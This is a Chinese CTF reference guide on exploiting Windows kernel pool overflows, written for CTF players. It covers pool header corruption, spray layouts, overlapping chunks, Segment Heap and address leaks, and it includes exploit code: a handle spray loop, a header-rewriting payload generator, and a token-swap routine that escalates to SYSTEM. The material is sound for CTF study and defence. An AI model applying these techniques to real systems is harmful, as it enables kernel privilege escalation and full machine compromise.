---
title: "CTF Pwn - Windows 内核池溢出与 Pool 喷射"
categories: ["pwn"]
topics:
  - "Pool Header 与块大小对齐"
  - "Lookaside 与 Segment Heap 差异"
  - "Pool 喷射序列设计"
  - "地址泄漏与内核基址"
signals:
  - "驱动 DeviceIoControl 把用户缓冲区直接 memcpy 到池分配"
  - "崩溃在 0xdeadbeef 或非规范地址，BugCheck 19/3B/C2"
  - "Windows 10 1903+ 且目标进程启用了 Segment Heap"
  - "题目提供驱动 .sys 与符号或调试输出"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Pwn - Windows 内核池溢出与 Pool 喷射

> **适用版本**：Windows 10 1607–22H2、Windows 11 21H2–24H2 x64；WinDbg Preview；WDK 10.0.22621；池头校验与 VS chunk 编码随 build 变化，偏移一律需实测
> **最后更新**：2026-12-10
> **覆盖**：POOL_HEADER 位域，相邻块头破坏，喷射对象选型与 0x30/0x60/0x100 步长，Segment Heap 下的退化，KASLR 与池地址泄漏，token/PTE 收尾，WinDbg 与 Driver Verifier 定位
> **参考**：Microsoft Learn 池分配与 Segment Heap 文档、Windows Internals、WinDbg 扩展命令文档、ReactOS ARM3 池实现、Project Zero 博客

**与既有文章的分工**：`pwn-windows-kernel.md` 覆盖驱动题的通用提权链（IOCTL 解码、令牌窃取、SMEP/SMAP 绕过），`pwn-windows-userland.md` 覆盖用户态 PE 与堆栈利用；本文只讲池分配器本身——块头怎么被改、空闲链怎么吐出重叠块，提权收尾只保留与池直接相关的接口。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**信号一：拷贝长度来自用户输入**：分发函数把 `IO_STACK_LOCATION.Parameters.DeviceIoControl.InputBufferLength` 直接当 `memcpy` 的长度，目的缓冲却是驱动自己 `ExAllocatePool*` 出来的固定块。反汇编里表现为目的指针来自分配返回值、长度来自 IRP 栈。先确认"分配尺寸"与"拷贝尺寸"是不是同一个变量。

**信号二：BugCheck 落在池校验上**：`0x19 BAD_POOL_HEADER`（块头不一致）、`0xC2 BAD_POOL_CALLER`（重复释放、池类型不符）、`0x3B SYSTEM_SERVICE_EXCEPTION`（改坏的指针已被解引用）。若崩溃地址是 `0xdeadbeef`、`0x4141414141414141` 或非规范地址，说明对象里的函数指针或链表指针已经被你写脏。

**信号三：目标 build 已换用 Segment Heap**：Win10 1903 起，64 位内核的一部分池分配由 `_SEGMENT_HEAP` 承载。崩溃栈出现 `nt!RtlpHpVsContextAllocateInternal`、`nt!RtlpHpVsChunkFree`，或 `!pool` 在你明确知道是分配起点的地址上认不出合法块头，基本就是 VS 分配器。

**信号四：附件给足调试条件**：题目同时给 `.sys`、`.pdb`（或符号服务器哈希）、`run.bat` 里的 `bcdedit /debug on` 与串口命名，甚至驱动里留着 `DbgPrint("[*] buf=%p\n", buf)`。有 `DbgPrint("%p")` 等于白送池块地址，比任何泄漏链都省事，先把所有格式串翻出来。

**信号五：池风水可控**：触发前允许反复创建句柄（event/semaphore/pipe/registry key）、分配 IRP 或发 `DeviceIoControl`，且这些操作与驱动块落在同一池页。`!poolused 2 <tag>` 与 `!poolfind <tag>` 能看出驱动用哪个 tag 分配；喷不出邻居，就没有溢出。

Triage 决策（按序命中即停）：

1. 先看拷贝长度是否可控：可控就直接算溢出字节数，不可控则回头找下标越界或格式化字符串。
2. 有 `DbgPrint("%p")` 或完整符号：先拿池块地址与内核基址，再决定"溢出打邻居"还是"UAF 换对象"。
3. `!pool` 认不出块头：判定为 Segment Heap，按第 4 节走 VS chunk，别再试 `BlockSize`。
4. 相邻块是 lookaside 对象（IRP 等）：换喷普通池对象，lookaside 不走尺寸链，合并与切分规则不同。
5. 溢出量不足 0x10：只够改 `PreviousSize`/`PoolIndex`/`BlockSize` 的前几个字节，优先做只动 `BlockSize` 低字节的小幅放大。

## 核心知识点

### 1. POOL_HEADER 的位域与两种分配 API

- x64 块头 0x10 字节、x86 0x8 字节，粒度等于头大小；小端下 payload 的第 0x10/0x11/0x12/0x13 字节依次是 `PreviousSize`、`PoolIndex`、`BlockSize`、`PoolType`。
- `PreviousSize` 是物理前邻的块大小（用于向前合并），`BlockSize` 含自身块头；两者必须与邻居自洽。`PoolIndex` 在旧版本是池描述符下标，多处理器/NUMA 后语义变为节点相关。
- `BlockSize` 上限 0xFF（即 0xFF0 字节），请求超过约 0xFE0 走 big pool（页粒度、不挂尺寸链），改头骗链对它无效。
- `PoolType` 低几位区分 paged/nonpaged，另有配额位；置配额位时 +0x08 是 `ProcessBilled`，否则该 8 字节是回溯与 tag hash。
- `ExAllocatePoolWithTag(PoolType, size, tag)`：旧接口、不清零，tag 直接写进块头。
- `ExAllocatePool2(POOL_FLAG_*, size, tag)`：Win10 2004 起可用，默认清零（`POOL_FLAG_UNINITIALIZED` 可关），无 tag 重载，失败返回 NULL。

```c
/* x64：头 0x10、粒度 0x10；x86：头 0x8、粒度 0x8 */
typedef struct _POOL_HEADER {
    ULONG Ulong1;    /* +0x00 byte0 PreviousSize | byte1 PoolIndex
                              byte2 BlockSize    | byte3 PoolType */
    ULONG PoolTag;   /* +0x04 小端存放，!pool 显示时翻转 */
    union { struct _EPROCESS *ProcessBilled; USHORT BackTraceIndex, TagHash; };
} POOL_HEADER;       /* +0x08 起 8 字节；sizeof == 0x10 */
```

失败分支：把 `BlockSize` 当字节数算会让邻居地址整体偏 0x10 倍，喷出来的"相邻"实际隔着 0x100 字节；`BlockSize = 0` 的块在释放时直接 `BAD_POOL_HEADER`。

### 2. 喷射对象与 0x30/0x60/0x100 步长

- `Event`/`Semaphore`：`NtCreateEvent` 分配 `_KEVENT`（约 0x30 体）、`NtCreateSemaphore` 分配 `_KSEMAPHORE`，加对象头后落在 0x40–0x60 档；内容几乎不可控，只适合占位与接收溢出。
- `NamedPipe`：`NpFsdCreate` 处理 `NtCreateNamedPipeFile` 时按名字与 EA 长度分配请求缓冲，管道名与 EA 数据全程可控，是"既要尺寸又要内容"的首选；同名多实例还能批量刷同尺寸块。
- `Registry Key`：`NtCreateKey` 的 `_CM_KEY_BODY` 在 0x60 档上下，key 名被拷进 `_CM_KEY_NODE` 尾部，可控但受 UTF-16 与名长限制；句柄上限高、可按名精确释放。
- `Bitmap`：win32k 的 `CreateBitmap`/`SetBitmapBits` 在 session pool 分配 `_SURFOBJ`/`_BITMAP`，像素内容全可控；session pool 与 paged/nonpaged pool 不互通，喷错池就白费。
- `Token`：`_TOKEN` 在 0x2xx 档且随 build 变化，内容不可控，通常不是喷的对象而是被改的对象（`_EPROCESS.Token` 指向它）。
- 步长策略：先按 victim 的 `BlockSize` 反推要吞几个邻居，再用 0x30/0x60/0x100 三档各铺一轮，同档对象越密，溢出后撞上"你认识的结构"的概率越高。

```c
/* 三档各喷一段，句柄全部留着；触发前再挖洞给 victim 落位 */
for (int i = 0; i < N; i++) {
    h_ev[i]   = CreateEventW(NULL, FALSE, FALSE, NULL);      /* ~0x40 */
    h_sem[i]  = CreateSemaphoreW(NULL, 0, 0x7f, NULL);       /* ~0x60 */
    h_pipe[i] = CreateNamedPipeW(name_of(i), PIPE_ACCESS_DUPLEX,
                 PIPE_TYPE_BYTE | PIPE_WAIT, 1, 0x100, 0x100, 0, NULL);
}
for (int i = N / 3; i < N / 3 + GAP; i++) CloseHandle(h_ev[i]);
```

失败分支：只喷一种对象、只用一个步长，溢出撞到的多是自己的块，读不到有用字段；表现为第二次溢出时整页都是自己的数据，结构全错。

### 3. 溢出面：只改 0x10 也能做池腐败

- 0x10 字节的溢出正好覆盖相邻块的整个 `POOL_HEADER`，四个字段加 tag、加尾 8 字节全部可控。
- 主路是放大：把 victim 的 `BlockSize` 改大，让它"吞掉"后面若干仍在使用的块，释放时 free 按新尺寸把它挂进 `ListHeads[BlockSize]`。
- 二次分配：立刻申请同尺寸（如 0x400 档）的缓冲，分配器从大链上摘下这块并整块交出，于是你拿到一块覆盖了多个邻居的缓冲，按固定偏移写假对象即等价于对邻居的任意写。
- 次路是收缩：`BlockSize` 改小后 free 会多出一段无主空间，随后的小分配落进去，与还在用的邻居重叠；空间小但更隐蔽。
- 约束一：池块不能跨 0x1000 页，放大后的新尾巴必须仍在同一页，否则释放时 `BAD_POOL_HEADER`。
- 约束二：free 会校验池类型合法、`BlockSize` 非零、下一块 `PreviousSize` 与你的尺寸自洽；checked 与 verifier 构建最严，release 宽松但页边界照样抓。
- 约束三：`PoolTagHash` 由 tag 与每次启动的随机 key 混算，free 时重算比对；改尺寸不受它保护，但不要顺手改 tag 的 4 字节。

```c
/* payload 前 alloc_size 字节是合法数据，紧接的 0x10 落在邻块头上 */
uint8_t *hdr = payload + alloc_size;
hdr[0x00] = prev_size_units;  hdr[0x01] = pool_index;    /* 前邻大小/池索引 */
hdr[0x02] = 0x40;             hdr[0x03] = orig_pool_type; /* 0x400 字节/原类型 */
*(uint32_t *)(hdr + 0x04) = orig_tag;    /* PoolTag 原样，改了就过不了 hash */
/* free 被改大的块后再申请 0x400 档，拿到与邻居重叠的缓冲 */
```

失败分支：新尾巴跨页、或尾巴处那一块的 `PreviousSize` 与你的 `BlockSize` 对不上，free 立刻 `0x19`；先用 `!pool` 把整页块列全再挑放大目标。

### 4. Segment Heap：VS chunk 取代了块头

- Win10 1903 起，64 位内核有相当一部分池分配走 `_SEGMENT_HEAP`：`RtlpHpAllocWithTag` → `RtlpHpVsContextAllocate`，老的 `_POOL_DESCRIPTOR.ListHeads[]` 只在兼容路径上仍有效。
- VS 分配器以 `_HEAP_VS_SUBSEGMENT` 为单位管理 0x10000 的段，小块按 0x10 粒度切分，每块自带 `_HEAP_VS_CHUNK_HEADER`；用户态 LFH"只有 bitmap、无块头"的形态在这里不成立。
- 关键差别：VS chunk 的尺寸与分配位被编码（`Sizes` 与 `EncodedStamp` 用堆级 cookie 混算），线性溢出写进去的不是明文尺寸，必须重算编码才能得到"合法且更大"的 chunk。
- 于是传统 pool overflow 退化成普通堆溢出：要么越界写进下一个 chunk 的用户数据（victim 是小对象时直接改其字段），要么改相邻 chunk 的编码做 overlapping chunk。
- 判读：`dt nt!_HEAP_VS_CHUNK_HEADER <addr>` 能解出合理 `Sizes` 而 `dt nt!_POOL_HEADER` 字段自相矛盾，就是 VS；反之老池两套都能自洽。
- `UserBlock` 视角：`_SEGMENT_HEAP.UserContext`/`UserBlock` 让同一段内存既可被当堆元数据又可被当用户块解释，这种双解释正是改指针比改尺寸更值钱的原因。
- 版本敏感：19H1、20H2、22H2 之间 chunk 编码与 subsegment 字段都动过，跨 build 抄常量必崩，用 `dt` 现场解。

```text
0: kd> !pool ffff8a0a`12345000        /* 老池：四字段应自洽 */
0: kd> dt nt!_POOL_HEADER ffff8a0a`12345000
0: kd> dt nt!_HEAP_VS_CHUNK_HEADER ffff8a0a`12345000
0: kd> !poolval ffff8a0a`12345000     /* 老池校验器，VS 块会报非法 */
0: kd> x nt!*VsContext*               /* 当前 build 的 VS 入口 */
```

失败分支：把 VS chunk 当 `POOL_HEADER` 解，会看到"tag 是随机数、BlockSize 巨大"的假象，据此构造的 payload 只会把邻居写成乱码。

### 5. 泄漏、任意写与收尾

- 基址：`NtQuerySystemInformation(SystemModuleInformation=11)` 返回模块数组，通常第 0 项是 `ntoskrnl.exe`，`ImageBase` 即内核基址；新版 build 已把它收紧到需要 `SeDebugPrivilege`，失败改 `EnumDeviceDrivers` 或驱动 `DbgPrint`。
- 池地址：`SystemHandleInformation`(16) 给出每个句柄指向的对象地址（内核 VA），配合对象头偏移可反推喷射块的落点，用来算"邻居是我的第几个句柄"。
- 任意写：重叠块里改队列或链表的 `LIST_ENTRY.Blink`，触发 `RemoveEntryList` 即得一次 `*(Blink) = Flink`；也可直接改 victim 对象里的回调指针。
- 收尾 A（data-only，最稳）：把 `_EPROCESS.Token` 换成 `PsInitialSystemProcess` 的 token 值；`Token` 是 `_EX_FAST_REF`，低 4 位是引用计数，写入时保留自己的低 4 位。
- 收尾 B（控制流）：把回调指到 `RtlSetProcessIsCritical` 这类参数少、副作用固定的例程，先证明控制流落在手里；它只是把进程标成 critical（防 watchdog 杀），并不提权，确认命中后换 A 或 C。
- 收尾 C（PTE）：Win10 1903+ 的 PTE 基址已随机化，`0xFFFFF68000000000` 那套公式失效；用 `u nt!MiGetPteAddress` 或 `nt!MiPteBase` 取当前基址，再改目标页 PTE 为可写，从用户态直接改内核数据。

```c
uint64_t nt  = ((SYSTEM_MODULE_INFORMATION *)buf)->Modules[0].ImageBase;
uint64_t tok = 0x360;                     /* 按 build: dt nt!_EPROCESS Token */
uint64_t psys = nt + PsInitialSystemProcess_off;   /* 偏移从 PDB 取 */
/* 重叠写：自己的 Token 换成 SYSTEM 的，保留自己的引用计数低 4 位 */
uint64_t sys_tok = *(uint64_t *)(psys + tok);
uint64_t cur_tok = *(uint64_t *)(cur_eproc + tok);
*(uint64_t *)(cur_eproc + tok) = (sys_tok & ~0xFULL) | (cur_tok & 0xF);
```

失败分支：`SystemModuleInformation` 返回 `STATUS_ACCESS_DENIED` 时不要硬试，先 `EnumDeviceDrivers`；token 偏移抄错会写坏相邻字段，表现是进程立刻退出而不是提权。

### 6. 调试：先定位头，再谈利用

- `!pool <addr>` 按块头逐个走邻居，给出 size/previous size/tag 与 Allocated/Free；溢出后第一件事就是它，能直接看出 `BlockSize` 是否被你改大。size 列是池单位，x64 要乘 0x10。
- `!poolval <addr>` 校验整页的池头一致性，报 corrupted 时会列出该页每块，用来定位是哪一块的头先坏。
- `!verifier 3 <driver>` 打印该驱动最近的分配与释放记录（含地址与 tag），配合其它标志位还能看 IRP 与池统计，标志语义以文档为准。
- Special Pool：`verifier /flags 0x1 /driver MyDriver.sys` 后重启，每次分配独占页尾并跟一个 guard page，第一字节越界就是 `0xC1 SPECIAL_POOL_DETECTED_MEMORY_CORRUPTION`，崩溃点正是溢出指令。
- `gflags /k` 开内核调试相关标志，`gflags /r +ptg` 打开池标记并需重启；没有 tag 的块在 `!pool` 里显示的 tag 无意义。
- 双机：`bcdedit /debug on` 加串口或网络 `WinDbg -k`，在 `nt!ExFreePoolWithTag` 下断点，第一次看到被改的头就停，比等蓝屏快得多。

```text
0: kd> !pool ffff8a0a`12345000        /* 逐块列出邻居与 tag */
0: kd> !poolval ffff8a0a`12345000    /* 整页池头一致性校验 */
0: kd> !verifier 3 chal.sys          /* 该驱动的分配/释放日志 */
0: kd> bp nt!ExFreePoolWithTag
verifier /flags 0x1 /driver chal.sys  /* 管理员 cmd：Special Pool */
gflags /r +ptg                        /* 池标记，重启生效 */
```

失败分支：装上 Special Pool 后驱动自己的正常分配也被隔离，喷量骤降、漏洞可能不再触发，定位完立刻 `verifier /reset` 关掉再复现。

## 攻击链与解题流程

### Step 1：定位 IOCTL 与拷贝长度

**目的**：确认溢出是"分配小于拷贝"，并量出能写多远。
**命令**：`!drvobj \Driver\chal 2` 拿 `DeviceObject` 与 `MajorFunction`，反汇编 `IRP_MJ_DEVICE_CONTROL` 分支，比对 `ExAllocatePool*` 的 size 与 `memcpy` 的 length 是否同源。
**失败分支**：同源说明不是长度溢出，改看 `METHOD_NEITHER` 下直接解引用用户指针（可能是任意写）；没有 `memcpy` 就看 `RtlCopyUnicodeString` 或结构体逐字段赋值。

### Step 2：量出池块与邻居

**目的**：知道 victim 的 `BlockSize`、所在页，以及哪个喷对象能落在它后面。
**命令**：`!pool <addr>`、`!poolused 2 <tag>`、`!poolfind <tag>`；反复触发看块地址是否稳定。
**失败分支**：地址每次都变说明有 lookaside 或 Segment Heap 插手；前者换对象，后者按第 4 节走 VS chunk。

### Step 3：布置风水

**目的**：让"驱动块 + 目标对象"在页内相邻且顺序可控。
**命令**：按第 2 节三档步长喷，`CloseHandle` 挖洞，再让驱动分配落进洞里；用 `!pool` 抽查 3 到 5 个样本页确认顺序。
**失败分支**：命中率低就加大喷量并用 `SetThreadAffinityMask` 固定 CPU，per-CPU 池会打散布局；也可改成"溢出后立刻喷"，让 victim 主动落进被放大的空闲块。

### Step 4：改头、释放、重叠分配

**目的**：把 0x10 的线性写变成对邻居的任意写。
**命令**：payload 按第 3 节拼；`ExFreePoolWithTag` 之后立刻发起同尺寸申请，把重叠块取回。
**失败分支**：`0x19` 说明尾巴跨页或 `PreviousSize` 不自洽，缩小放大量；free 成功但重叠块内容不对，检查是不是被 lookaside 截胡。

### Step 5：泄漏与提权

**目的**：把重叠写变成 SYSTEM 或任意内核读写。
**命令**：先 `SystemModuleInformation` 或 `DbgPrint` 拿基址，再按第 5 节改 token 或 PTE，最后 `whoami` 与读 flag 验证。
**失败分支**：泄漏被拒就换 `EnumDeviceDrivers`；提权后进程立刻死，说明写坏了 `Token` 的引用计数或相邻字段，回头核对偏移。

## 常见变体与绕过

- 溢出量只有 1–3 字节：只够改 `BlockSize` 低字节，把 0x10 放大成 0xF0 一类半页尺寸，仍可能吞掉一两个邻居。
- 驱动改用 `ExAllocatePool2`：块默认清零，喷出来的内容全是 0，别指望读残留指针，泄漏只能走系统信息类接口。
- 目标块走 lookaside（IRP、部分事件对象）：释放进 per-CPU 单链表而非尺寸链，改 `BlockSize` 无效，要改打 UAF 换对象。
- 池页带 `PoolTagHash`：改 tag 立即炸、改尺寸不炸，构造 payload 时把原 tag 四字节原样写回。
- Segment Heap 目标：`BlockSize` 语义不存在，改打 VS chunk 的 `Sizes`/`EncodedStamp`，或干脆只做越界写用户数据。
- 有 HVCI/VBS：内核代码页不可写、`HalDispatchTable` 一类劫持失效，走 data-only 的 token 或 PTE 路线。

## 工具与脚本模板

解析 `!pool` 输出还原页内布局：先用 `.logopen /t pool.log` 保存，再逐行抓块地址、尺寸与 tag；`size` 列是池单位，乘 0x10 才是字节数。

    import re, sys
    for line in open(sys.argv[1]):
        m = re.search(r"([0-9a-f]{8}`?[0-9a-f]{8}) size:\s+([0-9a-f]+) "
                      r"previous size:\s+([0-9a-f]+)\s+\((\w+)\)\s+\*?(\S+)", line)
        if m:
            a, sz, pv, st, tag = m.groups()
            print(f"{a.replace('`','')} size={int(sz,16)*0x10:#06x} "
                  f"prev={int(pv,16)*0x10:#06x} {st} {tag}")

生成"改大 `BlockSize`"的 payload：`alloc` 是驱动那次分配的净荷长度，`new_units` 是希望吞掉的块数（单位 0x10），`tag` 必须与 `!pool` 里显示的原值一致。

    import struct
    alloc, new_units = 0x80, 0x40
    p  = b"A" * alloc                              # 合法数据区
    p += bytes([0x08, 0x00, new_units, 0x02])      # Prev/PoolIndex/Block/PoolType
    p += b"Tag1" + b"\x00" * 8                     # 原 tag + 头尾 8 字节
    open("payload.bin", "wb").write(p)             # 长度 = alloc + 0x10

核对喷量：`!poolused 2 <tag>` 看驱动的分配次数与峰值，`!poolfind <tag>` 定位样本块，`!poolval` 确认页还是干净的；三者配合可以在不重启的情况下判断风水是否已经跑偏。

## 易错点与验证

| 易错点 | 现象 | 纠正 |
|---|---|---|
| 把 `BlockSize` 当字节数 | 邻居地址整体差 0x10 倍 | x64 乘 0x10、x86 乘 0x8，先 `dt nt!_POOL_HEADER` 核对 |
| 放大后跨页 | free 立刻 `0x19 BAD_POOL_HEADER` | 新尾巴必须留在同一 0x1000 页，先 `!poolval` 看页边界 |
| 顺手改 `PoolTag` | `0x19` 且参数指向 tag 哈希不符 | tag 四字节原样写回，只动第 2 字节 |
| 拿 lookaside 对象当 victim | free 不报错但再次分配对不上 | IRP 等走 per-CPU 链，换普通池对象重做 |
| 在 Segment Heap 上找 `BlockSize` | `!pool` 认不出、`dt` 出乱码 | 改看 `_HEAP_VS_CHUNK_HEADER`，按编码尺寸构造 |
| 抄死偏移 | 换 build 就崩在无关位置 | 每次用 `dt nt!_EPROCESS Token`、`u nt!MiGetPteAddress` 现场取 |

## 进阶方向

- 量化 `_POOL_DESCRIPTOR.ListHeads[]` 的索引与切分行为：用 `!pool` 采样同尺寸块在页内的落点，反推"从大链切小"的策略。
- 研究 `PoolTagHash` 的 key 生成与更新时机，确认是否存在跨启动复用，以及 `!pool` 显示与真实字节的翻转关系。
- 在用户态复现 VS chunk 的编码路径，把"离线构造一个合法 chunk"做成工具，省掉每次都在调试器里手算。
- lookaside 与普通池的交叉：同一驱动混用 `ExInitializeNPagedLookasideList` 与 `ExAllocatePoolWithTag` 时，释放去向决定重叠块能否被拿回。
- 与 `pwn-windows-kernel.md` 的令牌窃取合流：把本文的重叠写当任意写原语，接 `_EPROCESS` 或 PTE 收尾，做成两段式 exp。

## 参考来源

1. Microsoft Learn：Pool Allocation（WDK 池分配总览，含 `ExAllocatePool2` 与 `ExAllocatePoolWithTag` 参考页）——https://learn.microsoft.com/en-us/windows-hardware/drivers/kernel/pool-allocation 访问于 2026-12-10
2. Microsoft Learn：Segment Heap（用户态段堆的结构与 VS/LFH 分配器）——https://learn.microsoft.com/en-us/windows/win32/memory/segment-heap 访问于 2026-12-10
3. Microsoft Learn：Windows Internals（第 7 版书籍页，内存管理与池章节）——https://learn.microsoft.com/en-us/sysinternals/resources/windows-internals 访问于 2026-12-10
4. Microsoft Learn：WinDbg `!pool` 扩展命令（块头字段与输出格式）——https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-pool 访问于 2026-12-10
5. Project Zero 博客（Windows 内核与池相关研究的索引入口）——https://googleprojectzero.blogspot.com/ 访问于 2026-12-10
6. ReactOS 源码：`ntoskrnl/mm/ARM3/pool.c`（可读的池分配与合并实现）——https://github.com/reactos/reactos/blob/master/ntoskrnl/mm/ARM3/pool.c 访问于 2026-12-10